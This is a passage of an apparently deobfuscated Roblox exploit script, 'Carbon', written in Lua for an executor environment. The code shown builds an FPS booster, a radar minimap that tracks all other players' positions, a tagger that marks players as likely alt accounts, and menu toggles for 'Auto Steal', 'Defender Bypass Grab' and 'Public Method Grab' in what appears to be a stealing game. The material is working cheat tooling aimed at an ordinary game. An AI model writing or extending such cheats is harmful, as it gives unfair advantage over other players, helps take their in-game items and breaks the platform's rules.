            end)
          end
          local v_1256 = fn_441()
          if v_1256 then
            actions._cf355 = v_1256.DescendantAdded:Connect(function()
              task.defer(fn_465)
            end)
            do
              tbl_178[#tbl_178 + 1] = actions._cf355
            end
          end
          if playerGui9 then
            for _, el_245 in ipairs({ "TradePrompts", "TradeLiveTrade" }) do
              local v_1257 = playerGui9:FindFirstChild(el_245)
              if v_1257 then
                tbl_178[#tbl_178 + 1] = v_1257.DescendantAdded:Connect(function()
                  task.defer(fn_465)
                end)
              end
            end
          end
        else
          fn_457(fn_464)
          fn_447(fn_456)
          for k_73 in pairs(tbl_177) do
            fn_456(k_73)
          end
        end
      end
    end
    fn_466()
    do
      local v_1258 = nil
      local value1258Child = nil
      local v_1259 = setmetatable({}, { __mode = "k" })
      local apVisConns = setmetatable({}, { __mode = "k" })
      local function fn_467()
        if not settings.hideAP then
          for k_74, conn in pairs(apVisConns) do
            if conn then
              pcall(function()
                conn:Disconnect()
              end)
            end
            apVisConns[k_74] = nil
          end
          for k_74, el_246 in pairs(v_1259) do
            if k_74.Parent then
              k_74.Visible = el_246
            end
            v_1259[k_74] = nil
          end
          return
        end
        local playerGui10 = localPlayer2:FindFirstChild("PlayerGui")
        playerGui10 = playerGui10 and playerGui10:FindFirstChild("TopbarStandard")
        local v_1260 = playerGui10 and playerGui10:FindFirstChild("Holders")
        if not v_1260 then
          return
        end
        for _, el_247 in ipairs(v_1260:GetChildren()) do
          for _, el_248 in ipairs(el_247:GetChildren()) do
            if el_248:IsA("GuiObject") then
              local iconImage = el_248:FindFirstChild("IconImage", true)
              if iconImage and tostring(iconImage.Image):find("95529031547606", 1, true) then
                if v_1259[el_248] == nil then
                  v_1259[el_248] = el_248.Visible
                end
                el_248.Visible = false
                if not apVisConns[el_248] then
                  apVisConns[el_248] = trackConnection2(el_248:GetPropertyChangedSignal("Visible"):Connect(function()
                    if settings.hideAP and el_248.Visible then
                      el_248.Visible = false
                    end
                  end))
                end
              end
            end
          end
        end
      end
      actions._cf349 = function(p_650)
        settings.hideAP = p_650
        fn_467()
        if p_650 then
          local playerGuiRoot = localPlayer2:FindFirstChild("PlayerGui")
          local topbar = playerGuiRoot and playerGuiRoot:FindFirstChild("TopbarStandard")
          if topbar and not v_1258 then
            v_1258 = trackConnection2(topbar.DescendantAdded:Connect(function(p_651)
              if p_651.Name == "IconImage" then
                task.defer(function()
                  if settings.hideAP then
                    fn_467()
                  end
                end)
              end
            end))
          elseif playerGuiRoot and not topbar and not value1258Child then
            value1258Child = trackConnection2(playerGuiRoot.ChildAdded:Connect(function(child)
              if child.Name == "TopbarStandard" and settings.hideAP then
                task.defer(function()
                  actions._cf349(true)
                end)
              end
            end))
          end
        elseif not p_650 then
          if v_1258 then
            pcall(function()
              v_1258:Disconnect()
            end)
            v_1258 = nil
          end
          if value1258Child then
            pcall(function()
              value1258Child:Disconnect()
            end)
            value1258Child = nil
          end
        end
      end
    end
    do
      local lighting2 = services.Lighting
      local v_1261 = setmetatable({}, { __mode = "k" })
      local v_1262 = setmetatable({}, { __mode = "k" })
      local tbl_179 = {}
      local tbl_180 = {}
      local v_1263 = nil
      local v_1264 = nil
      if type(sethiddenproperty) == "function" and sethiddenproperty then
      else
      end
      local num_110 = 0
      local tbl_181 = {}
      local num_111 = 1
      local num_112 = 0
      local flag_95 = false
      local flag_96 = false
      local flag_97 = false
      local v_1265 = nil
      local connection8 = nil
      local connection9 = nil
      local function fn_469(p_652)
        return p_652
      end
      local function fn_470(p_653, p_654, p_655)
        p_653[p_654] = p_655
      end
      local function fn_471()
        local userGameSettings = UserSettings():GetService("UserGameSettings")
        local savedQualityLevel = userGameSettings.SavedQualityLevel
        userGameSettings.SavedQualityLevel = Enum.SavedQualitySetting.QualityLevel1
        return userGameSettings, savedQualityLevel
      end
      local function fn_472(p_656)
        local v_1266 = tbl_179[p_656]
        if not v_1266 then
          return
        end
        tbl_179[p_656] = nil
        v_1266.played:Disconnect()
        v_1266.ancestry:Disconnect()
      end
      local rec_71 = {
        walk = true,
        run = true,
        walkanim = true,
        runanim = true,
        walkanimation = true,
        runanimation = true,
      }
      local tbl_182 = { "walk", "run" }
      local function fn_473(p_657)
        local animationId = p_657.AnimationId
        return animationId:match("rbxassetid://(%d+)")
          or animationId:match("[?&]id=(%d+)")
          or animationId:match("^(%d+)$")
      end
      local function fn_474(p_658, p_659)
        local character51 = localPlayer2.Character
        if not character51 or not p_658:IsDescendantOf(character51) then
          return false
        end
        local animation = p_659.Animation
        if not animation then
          return false
        end
        local v_1267 = fn_473(animation)
        local animate = character51:FindFirstChild("Animate")
        if animate then
          for _, el_249 in ipairs(tbl_182) do
            local v_1268 = animate:FindFirstChild(el_249)
            if v_1268 then
              if
                v_1268 == animation
                or v_1268:IsA("Animation")
                  and v_1267
                  and fn_473(v_1268) == v_1267
              then
                return true
              end
              for _, el_250 in ipairs(v_1268:GetDescendants()) do
                if
                  el_250:IsA("Animation")
                  and (el_250 == animation or v_1267 and fn_473(el_250) == v_1267)
                then
                  return true
                end
              end
            end
          end
        end
        return rec_71[animation.Name:lower()] == true
          or rec_71[p_659.Name:lower()] == true
          or v_1267 == "180426354"
          or v_1267 == "507777826"
          or v_1267 == "507767714"
      end
      local function fn_475(p_660)
        --// Preserve native character locomotion animations
        return
      end
      local restoreFpsProperties = function(instance)
        local properties = v_1261[instance]
        if not properties then
          return
        end
        for property, value in pairs(properties) do
          pcall(function()
            instance[property] = value
          end)
        end
        v_1261[instance] = nil
      end
      local setFpsProperty = function(instance, property, value)
        local properties = v_1261[instance]
        if not properties then
          properties = {}
          v_1261[instance] = properties
        end
        if properties[property] == nil then
          local ok, original = pcall(function()
            return instance[property]
          end)
          if not ok then
            return false
          end
          properties[property] = original
        end
        return pcall(function()
          instance[property] = value
        end)
      end
      local function fn_478(p_662)
        local v_1269 = tbl_180[p_662]
        if not v_1269 then
          return
        end
        tbl_180[p_662] = nil
        for _, el_252 in pairs(v_1269) do
          el_252:Disconnect()
        end
      end
      local function fn_479(p_663, p_664, p_665)
        local tbl_183 = tbl_180[p_663]
        if not tbl_183 then
          tbl_183 = {}
          tbl_180[p_663] = tbl_183
          tbl_183.ancestry = p_663.AncestryChanged:Connect(function()
            if not p_663:IsDescendantOf(world2) then
              fn_478(p_663)
            end
          end)
        end
        if not tbl_183[p_664] then
          tbl_183[p_664] = p_663:GetPropertyChangedSignal(p_664):Connect(function()
            if flag_95 and num_110 == 2 and p_663[p_664] ~= p_665 then
              p_663[p_664] = p_665
            end
          end)
        end
        setFpsProperty(p_663, p_664, p_665)
      end
      local applyFpsProperties = function(container, descendants)
        local function apply(instance)
          if not instance.Parent or instance:GetAttribute("__AH") then
            return
          end
          if instance:IsA("BasePart") then
            setFpsProperty(instance, "CastShadow", false)
            if num_110 == 2 then
              setFpsProperty(instance, "Material", Enum.Material.SmoothPlastic)
              setFpsProperty(instance, "Reflectance", 0)
            end
          elseif
            instance:IsA("ParticleEmitter")
            or instance:IsA("Trail")
            or instance:IsA("Beam")
            or instance:IsA("Smoke")
            or instance:IsA("Fire")
            or instance:IsA("Sparkles")
            or instance:IsA("PostEffect")
          then
            setFpsProperty(instance, "Enabled", false)
          elseif num_110 == 2 and (instance:IsA("Decal") or instance:IsA("Texture")) then
            setFpsProperty(instance, "Transparency", 1)
          end
        end
        apply(container)
        if descendants then
          for _, instance in ipairs(container:GetDescendants()) do
            apply(instance)
          end
        end
      end
      local function fn_481()
        flag_95 = false
        if v_1265 then
          v_1265:Disconnect()
          v_1265 = nil
        end
        if connection8 then
          connection8:Disconnect()
          connection8 = nil
        end
        if connection9 then
          connection9:Disconnect()
          connection9 = nil
        end
        table.clear(tbl_181)
        table.clear(v_1262)
        for k_75 in pairs(tbl_180) do
          fn_478(k_75)
        end
        for k_76 in pairs(tbl_179) do
          fn_472(k_76)
        end
        if v_1263 then
          xpcall(fn_470, fn_469, v_1263, "SavedQualityLevel", v_1264)
          v_1263 = nil
          v_1264 = nil
        end
        num_110 = 0
        num_111 = 1
        num_112 = 0
        for k_77 in pairs(v_1261) do
          restoreFpsProperties(k_77)
        end
      end
      local function fn_482()
        local v_1270 = not flag_97 and running2 and not flag_96 and not settings.quickHide
        if v_1270 then
          local v_1271 = settings.extremeFPSBoost and 2
          if v_1271 then
            v_1270 = v_1271
          else
            v_1270 = settings.fPSBoost and 1
          end
          v_1270 = v_1270 or 0
        end
        local v_1272 = v_1270 or 0
        if v_1272 == 0 then
          fn_481()
          return
        end
        if flag_95 and num_110 == v_1272 then
          return
        end
        fn_481()
        flag_95 = true
        num_110 = v_1272
        setFpsProperty(lighting2, "GlobalShadows", false)
        setFpsProperty(lighting2, "EnvironmentSpecularScale", 0)
        if num_110 == 2 then
          setFpsProperty(lighting2, "EnvironmentDiffuseScale", 0)
          services.MaterialService:SetBaseMaterialOverride(Enum.Material.SmoothPlastic, "")
        end
        if num_110 == 2 and type(UserSettings) == "function" then
          local v_1273, v_1274, v_1275 = xpcall(fn_471, fn_469)
          if v_1273 then
            v_1263 = v_1274
            v_1264 = v_1275
          end
        end
        applyFpsProperties(world2, true)
        applyFpsProperties(lighting2, true)
        local onFpsDescendantAdded = function(instance)
          if flag_95 and running2 then
            applyFpsProperties(instance, true)
          end
        end
        connection8 = world2.DescendantAdded:Connect(onFpsDescendantAdded)
        connection9 = lighting2.DescendantAdded:Connect(onFpsDescendantAdded)
      end
      actions.setFpsBoost = function(p_666)
        settings.fPSBoost = p_666 == true
        fn_482()
      end
      actions.setExtremeFpsBoost = function(p_667)
        settings.extremeFPSBoost = p_667 == true
        fn_482()
      end
      actions._cf348 = function(p_668)
        flag_96 = p_668 == true
        fn_482()
      end
      actions.stopFpsBoost = function()
        flag_97 = true
        fn_481()
      end
    end
    actions.setFpsBoost = profiler:Wrap("FPS boost setup", actions.setFpsBoost, "elapsed")
    actions.setExtremeFpsBoost = profiler:Wrap("Extreme FPS setup", actions.setExtremeFpsBoost, "elapsed")


    --// Carbon Radar Minimap Module (Top-Down Viewport + North-Up)
    do
      local minimapState = {
        panel = nil,
        vp = nil,
        wm = nil,
        cam = nil,
        shade = nil,
        nLabel = nil,
        charClones = {},
        conns = {},
        mapLoaded = false,
      }

      local RANGE = 95
      local SIZE = 170
      local R = SIZE / 2 - 6
      local FOV = 24
      local H = RANGE / math.tan(math.rad(FOV / 2))
      local MAP_PARTS = { "Map", "Road", "Plots" }

      local function saveMinimapPos(pos)
        if not writefile then
          return
        end
        pcall(function()
          if makefolder and isfolder and not isfolder("Carbon") then
            makefolder("Carbon")
          end
          local payload = httpService:JSONEncode({
            scaleX = pos.X.Scale,
            offsetX = pos.X.Offset,
            scaleY = pos.Y.Scale,
            offsetY = pos.Y.Offset,
          })
          writefile("Carbon/minimap.json", payload)
        end)
      end

      local function loadMinimapPos()
        if isfile then
          local content = nil
          if isfile("Carbon/minimap.json") then
            content = readfile("Carbon/minimap.json")
          elseif isfile("minimap.json") then
            content = readfile("minimap.json")
          end
          if content then
            local ok, data = pcall(function()
              return httpService:JSONDecode(content)
            end)
            if ok and type(data) == "table" and data.offsetX and data.offsetY then
              return UDim2.new(data.scaleX or 1, data.offsetX, data.scaleY or 0, data.offsetY)
            end
          end
        end
        return UDim2.new(1, -SIZE - 20, 0, 90)
      end

      local function cloneMapInto(targetWm)
        for _, name in ipairs(MAP_PARTS) do
          local src = world2:FindFirstChild(name)
          if src then
            pcall(function()
              src.Archivable = true
              local c = src:Clone()
              if c then
                for _, d in ipairs(c:GetDescendants()) do
                  if
                    d:IsA("Script")
                    or d:IsA("LocalScript")
                    or d:IsA("ModuleScript")
                    or d:IsA("ParticleEmitter")
                    or d:IsA("Trail")
                    or d:IsA("Beam")
                    or d:IsA("Sound")
                    or d:IsA("Light")
                    or d:IsA("Fire")
                    or d:IsA("Smoke")
                    or d:IsA("ProximityPrompt")
                    or d:IsA("BillboardGui")
                    or d:IsA("SurfaceGui")
                  then
                    d:Destroy()
                  elseif d:IsA("BasePart") then
                    d.Anchored = true
                    d.CanCollide = false
                    d.CastShadow = false
                  end
                end
                c.Parent = targetWm
              end
            end)
          end
        end
      end

      local function updateCharClone(pl, realChar)
        local existing = minimapState.charClones[pl]
        if existing and existing.char == realChar and existing.model and existing.model.Parent then
          local hrp = realChar:FindFirstChild("HumanoidRootPart")
          if hrp then
            existing.model:PivotTo(realChar:GetPivot())
            local halo = existing.model:FindFirstChild("RadarHalo")
            if halo then
              halo.CFrame = hrp.CFrame * CFrame.Angles(0, 0, math.rad(90)) + Vector3.new(0, -2.4, 0)
            end
          end
          return existing.model
        end

        if existing and existing.model then
          existing.model:Destroy()
          minimapState.charClones[pl] = nil
        end

        if not realChar or not realChar.Parent or not minimapState.wm then
          return nil
        end

        local ok, clone = pcall(function()
          realChar.Archivable = true
          local c = realChar:Clone()
          realChar.Archivable = false
          return c
        end)

        if not ok or not clone then
          return nil
        end

        for _, d in ipairs(clone:GetDescendants()) do
          if d:IsA("Script") or d:IsA("LocalScript") or d:IsA("Sound") or d:IsA("ProximityPrompt") then
            d:Destroy()
          elseif d:IsA("BasePart") then
            d.Anchored = true
            d.CanCollide = false
            d.CastShadow = false
          end
        end

        local root = clone:FindFirstChild("HumanoidRootPart")
          or clone.PrimaryPart
          or clone:FindFirstChildWhichIsA("BasePart")
        if root then
          local halo = Instance.new("Part")
          halo.Name = "RadarHalo"
          halo.Shape = Enum.PartType.Cylinder
          halo.Size = Vector3.new(0.2, 5.2, 5.2)
          halo.CFrame = root.CFrame * CFrame.Angles(0, 0, math.rad(90)) + Vector3.new(0, -2.4, 0)
          halo.Material = Enum.Material.Neon
          halo.Color = (pl == localPlayer2) and CarbonTheme.Accent or (CarbonTheme.Accent2 or Color3.fromRGB(255, 75, 75))
          halo.Transparency = 0.2
          halo.Anchored = true
          halo.CanCollide = false
          halo.CastShadow = false
          halo.Parent = clone
        end

        clone.Parent = minimapState.wm
        minimapState.charClones[pl] = { model = clone, char = realChar }
        clone:PivotTo(realChar:GetPivot())
        return clone
      end

      local function initMinimap()
        if minimapState.panel then
          return
        end

        local panel = Instance.new("Frame")
        panel.Name = "RadarMap"
        panel.Size = UDim2.fromOffset(SIZE, SIZE)
        panel.Position = loadMinimapPos()
        panel.BackgroundColor3 = CarbonTheme.Base
        panel.BorderSizePixel = 0
        panel.Active = true
        panel.ZIndex = 5
        panel.Visible = false
        panel.Parent = carbonGui
        Instance.new("UICorner", panel).CornerRadius = UDim.new(1, 0)

        --// Carbon accent border gradient
        local stroke = Instance.new("UIStroke", panel)
        stroke.Color = CarbonTheme.Stroke
        stroke.Thickness = 2.5
        stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
        local uig = Instance.new("UIGradient", stroke)
        uig.Color = getGradientColors("edge")
        uig.Rotation = 45
        registerGradient(uig, "edge")

        --// Top-down 3D radar viewport
        local vp = Instance.new("ViewportFrame")
        vp.Size = UDim2.fromScale(1, 1)
        vp.BackgroundColor3 = CarbonTheme.Inset
        vp.Ambient = Color3.fromRGB(145, 145, 160)
        vp.LightColor = Color3.fromRGB(225, 225, 235)
        vp.LightDirection = Vector3.new(0, -1, 0)
        vp.ZIndex = 1
        vp.Parent = panel
        Instance.new("UICorner", vp).CornerRadius = UDim.new(1, 0)

        --// Radar surface tint overlay
        local shade = Instance.new("Frame")
        shade.Size = UDim2.fromScale(1, 1)
        shade.BackgroundColor3 = CarbonTheme.Base
        shade.BackgroundTransparency = 0.65
        shade.BorderSizePixel = 0
        shade.ZIndex = 2
        shade.Parent = panel
        Instance.new("UICorner", shade).CornerRadius = UDim.new(1, 0)

        --// Inner range ring
        local radarRing = Instance.new("Frame")
        radarRing.AnchorPoint = Vector2.new(0.5, 0.5)
        radarRing.Position = UDim2.fromScale(0.5, 0.5)
        radarRing.Size = UDim2.fromOffset(R * 1.1, R * 1.1)
        radarRing.BackgroundTransparency = 1
        radarRing.ZIndex = 3
        radarRing.Parent = panel
        Instance.new("UICorner", radarRing).CornerRadius = UDim.new(1, 0)
        local rStroke = Instance.new("UIStroke", radarRing)
        rStroke.Color = CarbonTheme.Stroke
        rStroke.Thickness = 1
        rStroke.Transparency = 0.65

        local wm = Instance.new("WorldModel")
        wm.Parent = vp
        local cam = Instance.new("Camera")
        cam.FieldOfView = FOV
        cam.Parent = vp
        vp.CurrentCamera = cam

        --// Fixed North compass marker
        local nLabel = Instance.new("TextLabel")
        nLabel.AnchorPoint = Vector2.new(0.5, 0)
        nLabel.Position = UDim2.new(0.5, 0, 0, 6)
        nLabel.Size = UDim2.fromOffset(16, 16)
        nLabel.BackgroundTransparency = 1
        nLabel.Font = CarbonTheme.FontBold
        nLabel.TextSize = 12
        nLabel.TextColor3 = CarbonTheme.Accent
        nLabel.TextStrokeTransparency = 0.25
        nLabel.TextStrokeColor3 = Color3.new(0, 0, 0)
        nLabel.Text = "N"
        nLabel.ZIndex = 11
        nLabel.Parent = panel

        minimapState.panel = panel
        minimapState.vp = vp
        minimapState.wm = wm
        minimapState.cam = cam
        minimapState.shade = shade
        minimapState.nLabel = nLabel

        --// Persistent drag positioning
        local dragging = false
        local dragStart = nil
        local startPos = nil

        minimapState.conns[#minimapState.conns + 1] = panel.InputBegan:Connect(function(input)
          if
            input.UserInputType == Enum.UserInputType.MouseButton1
            or input.UserInputType == Enum.UserInputType.Touch
          then
            dragging = true
            dragStart = input.Position
            startPos = panel.Position
          end
        end)

        minimapState.conns[#minimapState.conns + 1] = userInputService3.InputChanged:Connect(function(input)
          if
            dragging
            and (
              input.UserInputType == Enum.UserInputType.MouseMovement
              or input.UserInputType == Enum.UserInputType.Touch
            )
          then
            local delta = input.Position - dragStart
            panel.Position = UDim2.new(
              startPos.X.Scale,
              startPos.X.Offset + delta.X,
              startPos.Y.Scale,
              startPos.Y.Offset + delta.Y
            )
          end
        end)

        minimapState.conns[#minimapState.conns + 1] = userInputService3.InputEnded:Connect(function(input)
          if
            input.UserInputType == Enum.UserInputType.MouseButton1
            or input.UserInputType == Enum.UserInputType.Touch
          then
            if dragging then
              dragging = false
              saveMinimapPos(panel.Position)
              if config2 and config2.saveNow then
                config2.saveNow()
              end
            end
          end
        end)

        --// Toggle radar visibility on M
        minimapState.conns[#minimapState.conns + 1] = userInputService3.InputBegan:Connect(function(input, gp)
          if gp or not settings.minimap then
            return
          end
          if input.KeyCode == Enum.KeyCode.M then
            panel.Visible = not panel.Visible
          end
        end)

        --// Cleanup avatar clones on player leave
        minimapState.conns[#minimapState.conns + 1] = players2.PlayerRemoving:Connect(function(pl)
          local data = minimapState.charClones[pl]
          if data and data.model then
            data.model:Destroy()
          end
          minimapState.charClones[pl] = nil
        end)

        --// North-up radar camera update loop
        local lastRadarPlayersT = 0
        minimapState.conns[#minimapState.conns + 1] = runService3.RenderStepped:Connect(function()
          if not settings.minimap or not panel.Visible or not panel.Parent then
            return
          end

          local char = localPlayer2.Character
          local hrp = char and char:FindFirstChild("HumanoidRootPart")
          if not hrp then
            return
          end

          local origin = hrp.Position

          --// Lock radar orientation to world North (-Z)
          cam.CFrame = CFrame.lookAt(origin + Vector3.new(0, H, 0), origin, Vector3.new(0, 0, -1))

          --// Throttled 20Hz character avatar sync
          local now = os.clock()
          if now - lastRadarPlayersT < 0.05 then
            return
          end
          lastRadarPlayersT = now
          updateCharClone(localPlayer2, char)
          for _, pl in ipairs(players2:GetPlayers()) do
            if pl ~= localPlayer2 then
              updateCharClone(pl, pl.Character)
            end
          end
        end)
      end

      actions.setMinimap = function(enabled)
        settings.minimap = enabled == true
        if settings.minimap then
          initMinimap()
          if not minimapState.mapLoaded and minimapState.wm then
            cloneMapInto(minimapState.wm)
            minimapState.mapLoaded = true
          end
          if minimapState.panel then
            minimapState.panel.Visible = true
          end
        else
          if minimapState.panel then
            minimapState.panel.Visible = false
          end
        end
      end

      actions.stopMinimap = function()
        for _, c in ipairs(minimapState.conns) do
          pcall(function()
            c:Disconnect()
          end)
        end
        table.clear(minimapState.conns)
        for _, data in pairs(minimapState.charClones) do
          if data.model then
            data.model:Destroy()
          end
        end
        table.clear(minimapState.charClones)
        if minimapState.panel then
          minimapState.panel:Destroy()
          minimapState.panel = nil
        end
        minimapState.mapLoaded = false
      end

      if getgenv then
        getgenv().RadarMap = {
          Toggle = function(val)
            if val == nil then
              actions.setMinimap(not settings.minimap)
            else
              actions.setMinimap(val)
            end
          end,
          Unload = actions.stopMinimap,
        }
      end
    end
    local v_1276
    do
      local v_1277 = v_1214:AddTab("Main")
      local v_1278 = v_1214:AddTab("Player")
      local v_1279 = v_1214:AddTab("Visuals")
      local v_1280 = v_1214:AddTab("Admin")
      v_1276 = v_1214:AddTab("Settings")
      local getAddToggle = function(p_669, p_670, p_671, p_672, p_673, p_674)
        return p_669:AddToggle({
          Text = p_670,
          Desc = p_672,
          Cfg = p_671,
          NoBind = p_673,
          ForceBind = p_674,
          Default = settings[v_334.key(p_671)],
          Callback = function(p_675)
            settings[v_334.key(p_671)] = p_675
          end,
        })
      end
      local v_1282 = setmetatable({}, { __mode = "k" })
      state2.joinWindow = 60
      local v_1283 = setmetatable({}, { __mode = "k" })
      local v_1284 = setmetatable({}, { __mode = "k" })
      local num_113 = 0
      local tbl_184 = {}
      local function fn_483(p_676, p_677)
        if v_1283[p_676] then
          return
        end
        local v_1285 = tbl_184[p_676.UserId]
        if not v_1285 then
          num_113 += 1
          v_1285 = num_113
          tbl_184[p_676.UserId] = v_1285
        end
        v_1283[p_676] = v_1285
        v_1284[p_676] = p_677 == true
        if not p_677 then
          v_1282[p_676] = os.clock()
        end
      end
      trackConnection2(players2.PlayerAdded:Connect(function(p_678)
        fn_483(p_678, false)
      end))
      for _, el_253 in ipairs(players2:GetPlayers()) do
        fn_483(el_253, true)
      end
      actions._cf358 = function(p_679)
        return v_1283[p_679] or 0
      end
      actions._cf359 = function(p_680)
        local v_1286 = actions._cf358(p_680)
        local v_1287 = v_1286 % 10
        local v_1288 = v_1286 % 100
        local v_1289 = v_1288 >= 11 and v_1288 <= 13 and "th"
          or v_1287 == 1 and "st"
          or v_1287 == 2 and "nd"
          or v_1287 == 3 and "rd"
          or "th"
        return tostring(v_1286)
          .. v_1289
          .. " player"
          .. (v_1284[p_680] and " (already here)" or " joined")
      end
      local function fn_484(p_681, p_682)
        local leaderstats = p_681:FindFirstChild("leaderstats")
        leaderstats = leaderstats and leaderstats:FindFirstChild(p_682)
        if not leaderstats then
          return nil
        end
        local getValue = function()
          return leaderstats.Value
        end
        return getValue() or nil
      end
      actions._cf360 = function(p_683)
        return tonumber(fn_484(p_683, "Rebirths")) or 0
      end
      actions._cf361 = function(p_684)
        return tonumber(fn_484(p_684, "Steals")) or 0
      end
      actions._cf362 = function(p_685)
        local v_1290 = v_1282[p_685]
        if not v_1290 then
          return nil
        end
        return os.clock() - v_1290
      end
      actions._cf363 = function(p_686)
        local v_1291 = actions._cf362(p_686)
        local v_1292 = v_1291 ~= nil
        if v_1292 then
          v_1292 = v_1291 < (state2.joinWindow or 60)
        end
        return v_1292
      end
      actions.playerAttributes = function()
        local tbl_185 = {}
        for _, el_254 in ipairs(players2:GetPlayers()) do
          if el_254 ~= localPlayer2 then
            local v_1293 = actions._cf360(el_254)
            local v_1294 = actions._cf361(el_254)
            local v_1295 = el_254.AccountAge or 9999
            if v_1293 <= 2 and v_1294 <= 50 then
              tbl_185[el_254] = "LIKELY ALT"
            elseif v_1295 <= 30 and v_1293 <= 5 then
              tbl_185[el_254] = "NEW ACC  " .. v_1295 .. "d"
            end
          end
        end
        return tbl_185
      end
      actions.playerAttributes = profiler:Wrap("Player attributes", actions.playerAttributes, "elapsed")
      state2.warnIcon = utf8.char(9888) .. " "
      state2.dogeIcon = utf8.char(128021)
      actions._cf364 = function(p_687)
        return ("rbxthumb://type=AvatarHeadShot&id=%d&w=150&h=150"):format(p_687.UserId)
      end
      local v_1296 = nil
      local v_1297 = nil
      local v_1298 = nil
      local v_1299 = nil
      v_1277:AddSection("Auto Steal")
      state2.asNear = v_1277:AddToggle({
        Text = "Auto Steal Nearest",
        Cfg = "AutoStealNearest",
        Default = settings.autoStealNearest,
        Callback = function(p_694)
          settings.autoStealNearest = p_694
          if p_694 then
            settings.autoStealBest = false
            settings.autoStealPriority = false
            settings.defenderBypassGrab = false
            settings.publicMethodGrab = false
            if state2.asBest then
              state2.asBest:Set(false, false)
            end
            if state2.asPrio then
              state2.asPrio:Set(false, true)
            end
            if state2.asPublic then
              state2.asPublic:Set(false, false)
            end
            if state2.asDefender then
              state2.asDefender:Set(false, false)
            end
          elseif not actions._cf225() then
            actions._cf272()
          end
        end,
      })
      state2.asPrio = v_1277:AddToggle({
        Text = "Auto Steal Priority",
        Cfg = "AutoStealPriority",
        Default = settings.autoStealPriority,
        Callback = function(p_695)
          settings.autoStealPriority = p_695
          if state2.setPrioWindow then
            state2.setPrioWindow(p_695)
          end
          if p_695 then
            settings.autoStealBest = false
            settings.autoStealNearest = false
            if state2.asBest then
              state2.asBest:Set(false, false)
            end
            if state2.asNear then
              state2.asNear:Set(false, false)
            end
          elseif not actions._cf225() then
            actions._cf272()
          end
        end,
      })
      state2.asDefender = v_1277:AddToggle({
        Text = "Defender Bypass Grab",
        Cfg = "DefenderBypassGrab",
        Default = settings.defenderBypassGrab,
        Callback = function(p_696)
          settings.defenderBypassGrab = p_696
          if p_696 then
            settings.autoStealBest = false
            settings.autoStealNearest = false
            settings.publicMethodGrab = false
            if state2.asBest then
              state2.asBest:Set(false, false)
            end
            if state2.asNear then
              state2.asNear:Set(false, false)
            end
            if state2.asPublic then
              state2.asPublic:Set(false, false)
            end
          elseif not actions._cf225() then
            actions._cf272()
          end
        end,
      })
      state2.asPublic = v_1277:AddToggle({
        Text = "Public Method Grab",
        Cfg = "PublicMethodGrab",
        Default = settings.publicMethodGrab,
        Callback = function(p_697)
          settings.publicMethodGrab = p_697
          if p_697 then
            settings.pubMethod = true
            settings.pubSlotESP = true
            actions.setPublicSlotEsp(true)
          end
          if p_697 then
            settings.autoStealBest = false
            settings.autoStealNearest = false
            settings.defenderBypassGrab = false
            if state2.asBest then
              state2.asBest:Set(false, false)
            end
            if state2.asNear then
              state2.asNear:Set(false, false)
            end
            if state2.asDefender then
              state2.asDefender:Set(false, false)
            end
          elseif not actions._cf225() then
            actions._cf272()
          end
        end,
      })
      local function fn_503(p_698)
        local v_1333 = p_698.initVisible == true
        local num_115 = 0
        local pnl_53 = makeUI("Frame", {
          Position = UDim2.new(0.05, 0, 0.144, 0),
          Size = UDim2.new(0, 324, 0, 362),
          BorderSizePixel = 0,
          Visible = v_1333 and not settings.quickHide,
          Parent = v_1215,
        })
        bindColor(pnl_53, "BackgroundColor3", "Base")
        roundCorners(pnl_53, CarbonTheme.Corner)
        addBorder(pnl_53, 1.4)
        makeUI("UIPadding", {
          PaddingLeft = UDim.new(0, 8),
          PaddingRight = UDim.new(0, 8),
          PaddingTop = UDim.new(0, 8),
          PaddingBottom = UDim.new(0, 8),
          Parent = pnl_53,
        })
        tbl_36[p_698.pillName] = pnl_53
        fn_101(pnl_53, tbl_35[p_698.pillName])
        CarbonUI:SetMinSize(pnl_53, 300, 220)
        local pnl_54 = makeUI(
          "Frame",
          { Size = UDim2.new(1, 0, 0, 34), BackgroundTransparency = 1, Parent = pnl_53 }
        )
        local lbl_13 = makeUI("TextLabel", {
          Size = UDim2.new(1, -60, 1, 0),
          BackgroundTransparency = 1,
          Text = p_698.title,
          Font = CarbonTheme.FontBold,
          TextColor3 = CarbonTheme.Text,
          TextSize = 13,
          TextXAlignment = Enum.TextXAlignment.Left,
          Parent = pnl_54,
        })
        styleAccentText(lbl_13)
        local btn_prio_min = makeUI("TextButton", {
          AnchorPoint = Vector2.new(1, 0.5),
          Position = UDim2.new(1, -26, 0.5, 0),
          Size = UDim2.fromOffset(22, 22),
          Font = CarbonTheme.FontBold,
          Text = "-",
          TextColor3 = CarbonTheme.SubText,
          TextSize = 13,
          AutoButtonColor = false,
          BorderSizePixel = 0,
          Parent = pnl_54,
        })
        bindColor(btn_prio_min, "BackgroundColor3", "Inset")
        bindColor(btn_prio_min, "TextColor3", "SubText")
        roundCorners(btn_prio_min, 7)
        addBorder(btn_prio_min)
        local btn_22 = makeUI("TextButton", {
          AnchorPoint = Vector2.new(1, 0.5),
          Position = UDim2.new(1, 0, 0.5, 0),
          Size = UDim2.fromOffset(22, 22),
          Font = CarbonTheme.FontBold,
          Text = "x",
          TextColor3 = CarbonTheme.SubText,
          TextSize = 12,
          AutoButtonColor = false,
          BorderSizePixel = 0,
          Parent = pnl_54,
        })
        bindColor(btn_22, "BackgroundColor3", "Inset")
        bindColor(btn_22, "TextColor3", "SubText")
        roundCorners(btn_22, 7)
        addBorder(btn_22)
        makeDraggable(pnl_53, pnl_54)
        local prioDivider = bindColor(makeUI("Frame", {
          Position = UDim2.new(0, 0, 0, 35),
          Size = UDim2.new(1, 0, 0, 1),
          BorderSizePixel = 0,
          Parent = pnl_53,
        }), "BackgroundColor3", "Stroke")
        local selectedOwner = "All"
        local filterBar = makeUI("ScrollingFrame", {
          Position = UDim2.new(0, 0, 0, 40),
          Size = UDim2.new(1, 0, 0, 30),
          BackgroundTransparency = 1,
          BorderSizePixel = 0,
          ScrollBarThickness = 0,
          CanvasSize = UDim2.new(0, 0, 0, 0),
          AutomaticCanvasSize = Enum.AutomaticSize.X,
          ScrollingDirection = Enum.ScrollingDirection.X,
          Parent = pnl_53,
        })
        makeUI("UIListLayout", {
          FillDirection = Enum.FillDirection.Horizontal,
          Padding = UDim.new(0, 6),
          SortOrder = Enum.SortOrder.LayoutOrder,
          VerticalAlignment = Enum.VerticalAlignment.Center,
          Parent = filterBar,
        })
        local str_55 = ""
        local searchWrap = makeUI("Frame", {
